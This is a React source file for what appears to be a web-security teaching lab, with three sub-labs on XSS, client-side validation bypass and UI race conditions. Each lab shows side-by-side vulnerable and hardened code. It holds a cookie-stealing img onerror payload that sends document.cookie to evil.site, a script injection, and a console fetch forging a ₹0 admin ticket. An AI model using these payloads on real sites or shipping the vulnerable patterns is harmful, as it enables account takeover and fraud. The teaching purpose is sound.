import { useRef, useState } from 'react';
import { BrowserWorkbench, DevTools } from '../components/BrowserWorkbench';
import { StudioShell } from '../components/StudioShell';
import { StudioFilm } from '../components/StudioFilm';
import { CodeDiffView } from '../components/CodeDiffView';
import { BOUNDARIES } from '../data/curriculum';
import { parseHtmlForXssSandbox } from '../lib/engines';

const meta = BOUNDARIES[0];

interface RaceLog {
  id: number;
  query: string;
  delayMs: number;
  status: 'pending' | 'applied' | 'ignored';
}

export function BrowserStudio() {
  const [mode, setMode] = useState<'vulnerable' | 'hardened'>('vulnerable');
  const [tab, setTab] = useState('xss');

  // Sub-lab 1: XSS
  const [comment, setComment] = useState(
    'Great notes! <img src=x onerror="fetch(\'https://evil.site/?c=\'+document.cookie)">',
  );
  const [cspEnabled, setCspEnabled] = useState(false);

  // Sub-lab 2: Client Validation Bypass
  const [bypassResult, setBypassResult] = useState<string | null>(null);

  // Sub-lab 3: Async Race Condition
  const [raceLogs, setRaceLogs] = useState<RaceLog[]>([]);
  const [displayedSearch, setDisplayedSearch] = useState<string>('(waiting for query)');
  const raceSeqRef = useRef(0);

  const isHardened = mode === 'hardened';
  const xss = parseHtmlForXssSandbox(comment);
  const xssExecutes = !isHardened && xss.hasExecutablePayload && !cspEnabled;

  const resetRace = () => {
    raceSeqRef.current++;
    setDisplayedSearch('(waiting for query)');
    setRaceLogs([]);
  };

  const runRaceSimulation = () => {
    const base = raceSeqRef.current + 1;
    raceSeqRef.current = base + 1;

    setDisplayedSearch('Searching...');
    setRaceLogs([
      { id: base, query: 'CS (typed first — slow 900ms)', delayMs: 900, status: 'pending' },
      { id: base + 1, query: 'CS204 (typed second — fast 220ms)', delayMs: 220, status: 'pending' },
    ]);

    window.setTimeout(() => {
      if (raceSeqRef.current !== base + 1) return;
      setDisplayedSearch('Results for "CS204 · Systems & Security" (1 course)');
      setRaceLogs((prev) =>
        prev.map((r) => (r.id === base + 1 ? { ...r, status: 'applied' } : r)),
      );
    }, 220);

    window.setTimeout(() => {
      if (raceSeqRef.current !== base + 1) return;
      if (isHardened) {
        setRaceLogs((prev) =>
          prev.map((r) => (r.id === base ? { ...r, status: 'ignored' } : r)),
        );
      } else {
        setDisplayedSearch('STALE OVERWRITE: Results for "CS" (48 courses)!');
        setRaceLogs((prev) =>
          prev.map((r) => (r.id === base ? { ...r, status: 'applied' } : r)),
        );
      }
    }, 900);
  };

  return (
    <StudioShell
      badge="Boundary 01 / 07 · Untrusted Device"
      title={meta.title}
      subtitle={meta.subtitle}
      mode={mode}
      onModeChange={(next) => {
        setMode(next);
        setBypassResult(null);
        resetRace();
      }}
      tabs={[
        { id: 'xss', label: '1. XSS & DOM Trust' },
        { id: 'validation', label: '2. Client Validation Illusion' },
        { id: 'race', label: '3. Async UI Race Conditions' },
      ]}
      activeTab={tab}
      onTabChange={setTab}
      whyAiBreaks="AI reaches for innerHTML to render formatted text, hides privileged buttons only in React JSX, and writes useEffect(() => fetch(...)) without AbortController."
      verifyIn30s={meta.verifyIn30s}
      vivaQuestion={meta.vivaQuestion}
      vivaAnswer={meta.vivaAnswer}
      currentBoundaryIndex={0}
    >
      <StudioFilm title="Why Your Browser Is Enemy Territory" mediaPath="/media/browser/untrusted-client" duration="2:15" />
      {tab === 'xss' && (
        <BrowserWorkbench title="Course discussion" path="/courses/cs204/discussion">
          <section className="pane">
            <div className="pane__head">
              <span className="pane__title">Course discussion</span>
              <span className={`pill ${xssExecutes ? 'pill--danger' : 'pill--safe'}`}>
                {xssExecutes ? 'Active markup flagged' : 'Text inspected'}
              </span>
            </div>
            <div className="pane__body">
              <div className="field">
                <label htmlFor="xss-input">Student comment</label>
                <textarea
                  id="xss-input"
                  className="textarea mono"
                  rows={3}
                  value={comment}
                  onChange={(e) => setComment(e.target.value)}
                />
              </div>

              <div className="chip-row">
                <button
                  type="button"
                  className="btn btn--sm btn--danger"
                  onClick={() =>
                    setComment('<img src=x onerror="fetch(\'https://evil.site/?c=\'+document.cookie)">')
                  }
                >
                  Inject &lt;img onerror&gt;
                </button>
                <button
                  type="button"
                  className="btn btn--sm btn--danger"
                  onClick={() => setComment('<script>alert("hijacked")</script>')}
                >
                  Inject &lt;script&gt;
                </button>
                <button
                  type="button"
                  className="btn btn--sm"
                  onClick={() => setComment('Midterm review is in SEAS-302 at 10:00.')}
                >
                  Plain text
                </button>
              </div>

              <div className="toggle-grid">
                <button
                  type="button"
                  className={`toggle-pill ${cspEnabled ? 'is-on' : ''}`}
                  onClick={() => setCspEnabled((c) => !c)}
                >
                  CSP Header (script-src &apos;self&apos;): {cspEnabled ? 'ON' : 'OFF'}
                </button>
              </div>

              <div className={`callout ${xssExecutes ? 'callout--danger' : 'callout--safe'}`}>
                <strong>Simulated Browser Outcome:</strong>{' '}
                {isHardened
                  ? `Rendered via textContent — browser displayed literal characters: ${comment || '(empty)'}`
                  : xssExecutes
                    ? 'This input contains active markup. The inspector flags the risk of inserting it as HTML.'
                    : xss.hasExecutablePayload && cspEnabled
                      ? 'Defense in depth: innerHTML injected the broken node, but Content-Security-Policy blocked the inline script handler.'
                      : 'No executable HTML payload detected in this comment.'}
              </div>
            </div>
          </section>

          <DevTools panel="Elements">
            <div className="pane__head">
              <span className="pane__title">Document tree</span>
              <span className="pill">{isHardened ? 'textContent' : 'innerHTML'}</span>
            </div>
            <div className="pane__body">
              <div className="bw-dom">
                <div className="bw-dom-root">#document <span> / article.comment</span></div>
                {comment.length === 0 ? <p className="bw-dom-empty">No child nodes.</p> :
                  (isHardened ? [{ text: comment, kind: 'text' as const, reason: '' }] : xss.tokens).map((tok, i) => (
                    <div key={i} className={`bw-dom-child ${tok.kind === 'danger' ? 'bw-dom-child--flagged' : ''}`}>
                      <b>{tok.kind === 'danger' ? 'Flagged element' : tok.kind === 'tag' ? 'Element' : 'Text node'}</b>
                      <code>{tok.text}</code>
                      {tok.reason && <small>{tok.reason}</small>}
                    </div>
                  ))}
              </div>

              <CodeDiffView
                title="src/components/CommentCard.tsx"
                badge={isHardened ? 'Auto-escaped' : 'Raw HTML sink'}
                lines={
                  isHardened
                    ? [
                        { lineNumber: 1, code: '// Safe: React text interpolation / textContent escapes < and >' },
                        { lineNumber: 2, code: 'return <p className="comment-body">{commentText}</p>;', state: 'fixed' },
                      ]
                    : [
                        { lineNumber: 1, code: '// Vulnerable: lets any student inject executable HTML/JS' },
                        { lineNumber: 2, code: 'commentEl.innerHTML = commentText;', state: 'bug' },
                      ]
                }
              />
            </div>
          </DevTools>
        </BrowserWorkbench>
      )}

      {tab === 'validation' && (
        <BrowserWorkbench title="Event checkout" path="/events/checkout">
          <section className="pane">
            <div className="pane__head">
              <span className="pane__title">Event ticket checkout</span>
              <span className={`pill ${isHardened ? 'pill--safe' : 'pill--danger'}`}>
                {isHardened ? 'Server-Side Pricing' : 'Client-Trusted Price'}
              </span>
            </div>
            <div className="pane__body">
              <p>
                The React form disables the price field at <strong>₹500</strong> and hides the{' '}
                <strong>Admin Free Pass</strong> button. A student opens DevTools Console and sends
                a direct <code>fetch()</code> bypassing the UI completely.
              </p>

              <div className="field">
                <label htmlFor="locked-price">UI Form Field (disabled in React)</label>
                <input id="locked-price" className="input mono" value="₹500 (disabled)" disabled />
              </div>

              <button
                type="button"
                className="btn btn--danger"
                onClick={() =>
                  setBypassResult(
                    isHardened
                      ? '400 Bad Request — Server ignored client price/role fields, looked up ticket price (₹500) from database, and rejected tampered request.'
                      : '201 Created — Ticket issued for ₹0 with role="admin"! Server trusted req.body.price and req.body.role blindly.',
                  )
                }
              >
                Run Raw fetch() Bypass (price: 0, role: &quot;admin&quot;)
              </button>

              {bypassResult && (
                <div className={`callout ${isHardened ? 'callout--safe' : 'callout--danger'}`}>
                  {bypassResult}
                </div>
              )}
            </div>
          </section>

          <DevTools panel="Console">
            <div className="pane__head">
              <span className="pane__title">Request and handler</span>
              <span className="pill">DevTools Console</span>
            </div>
            <div className="pane__body">
              <CodeDiffView
                title="Attacker payload pasted into Chrome Console"
                lines={[
                  { lineNumber: 1, code: 'await fetch("/api/tickets", {' },
                  { lineNumber: 2, code: '  method: "POST",' },
                  { lineNumber: 3, code: '  headers: { "Content-Type": "application/json" },' },
                  { lineNumber: 4, code: '  body: JSON.stringify({ eventId: "fest-26", price: 0, role: "admin" }),', state: 'bug' },
                  { lineNumber: 5, code: '});' },
                ]}
              />
              <CodeDiffView
                title="src/routes/tickets.ts"
                badge={isHardened ? 'Server authority' : 'Trusts req.body'}
                lines={
                  isHardened
                    ? [
                        { lineNumber: 1, code: 'const event = await db.getEventById(req.body.eventId);', state: 'fixed' },
                        { lineNumber: 2, code: 'const amount = event.priceInr; // Never read price from client!', state: 'fixed' },
                      ]
                    : [
                        { lineNumber: 1, code: 'const { eventId, price, role } = req.body;', state: 'bug' },
                        { lineNumber: 2, code: 'await db.createTicket({ eventId, amount: price, role });', state: 'bug' },
                      ]
                }
              />
            </div>
          </DevTools>
        </BrowserWorkbench>
      )}

      {tab === 'race' && (
        <BrowserWorkbench title="Course search" path="/courses/search">
          <section className="pane">
            <div className="pane__head">
              <span className="pane__title">Course search</span>
              <span className={`pill ${isHardened ? 'pill--safe' : 'pill--danger'}`}>
                {isHardened ? 'AbortController Active' : 'No Cancellation'}
              </span>
            </div>
            <div className="pane__body">
              <p>
                Mira types <code>CS</code> then immediately types <code>CS204</code>. Because
                network latencies vary, the older broader search (900ms) finishes <em>after</em> the
                newer specific search (220ms).
              </p>

              <button type="button" className="btn btn--primary" onClick={runRaceSimulation}>
                Simulate Typing &quot;CS&quot; then &quot;CS204&quot;
              </button>

              <div
                className={`callout ${
                  displayedSearch.startsWith('STALE') ? 'callout--danger' : 'callout--info'
                }`}
              >
                <strong>Currently rendered in UI:</strong> {displayedSearch}
              </div>
            </div>
          </section>

          <DevTools panel="Network">
            <div className="pane__head">
              <span className="pane__title">Request waterfall</span>
              <span className="pill">{isHardened ? 'Stale response dropped' : 'Last-to-arrive wins'}</span>
            </div>
            <div className="pane__body">
              <div className="bw-waterfall">
                {[900, 220].map((delay, i) => {
                  const log = raceLogs[i];
                  return (
                    <div key={log?.id ?? i} className="bw-waterfall-row">
                      <code>{i === 0 ? 'CS' : 'CS204'}</code>
                      <div className="bw-waterfall-track"><span
                        className={log ? 'is-running' : ''}
                        style={{ width: `${delay / 9}%`, animationDuration: `${delay}ms` }}
                      /></div>
                      <small>{delay} ms · {log?.status ?? 'idle'}</small>
                    </div>
                  );
                })}
              </div>

              <CodeDiffView
                title="src/components/CourseSearch.tsx"
                lines={
                  isHardened
                    ? [
                        { lineNumber: 1, code: 'useEffect(() => {' },
                        { lineNumber: 2, code: '  const ctrl = new AbortController();', state: 'fixed' },
                        { lineNumber: 3, code: '  fetch(`/api/courses?q=${q}`, { signal: ctrl.signal }).then(setRows);', state: 'fixed' },
                        { lineNumber: 4, code: '  return () => ctrl.abort();', state: 'fixed' },
                        { lineNumber: 5, code: '}, [q]);' },
                      ]
                    : [
                        { lineNumber: 1, code: 'useEffect(() => {' },
                        { lineNumber: 2, code: '  fetch(`/api/courses?q=${q}`).then(r => r.json()).then(setRows);', state: 'bug' },
                        { lineNumber: 3, code: '}, [q]); // Earlier slow fetch overwrites newer results!' },
                      ]
                }
              />
            </div>
          </DevTools>
        </BrowserWorkbench>
      )}
    </StudioShell>
  );
}
